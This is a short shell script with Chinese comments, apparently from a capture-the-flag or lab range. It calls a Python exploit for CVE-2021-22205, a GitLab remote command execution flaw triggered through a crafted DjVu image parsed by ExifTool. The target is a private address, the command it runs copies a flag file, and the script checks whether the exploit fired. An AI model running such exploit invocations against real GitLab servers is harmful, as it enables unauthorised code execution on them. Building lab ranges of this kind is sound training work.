#!/bin/sh
# gitlab01 — CVE-2021-22205，在 dev01 内执行
# 命令执行后把 Flag 写入 GitLab 容器的 /tmp/gitlab-flag，由宿主机脚本读取。
set -eu

echo "[*] gitlab01: 上传特制 DjVu，触发 ExifTool 命令执行"
out=$(python3 /opt/scripts/exploits/gitlab_cve_2021_22205.py \
  -t http://10.92.20.20 \
  -c 'cat /flag.txt > /tmp/gitlab-flag' 2>&1) || true
printf '%s\n' "$out"

case "$out" in
  *'漏洞已触发'*|*'Failed to process image'*)
    echo "[+] gitlab01 RCE 已触发，Flag 写入 /tmp/gitlab-flag"
    exit 0
    ;;
  *)
    echo "[-] gitlab01 漏洞未触发"
    exit 1
    ;;
esac
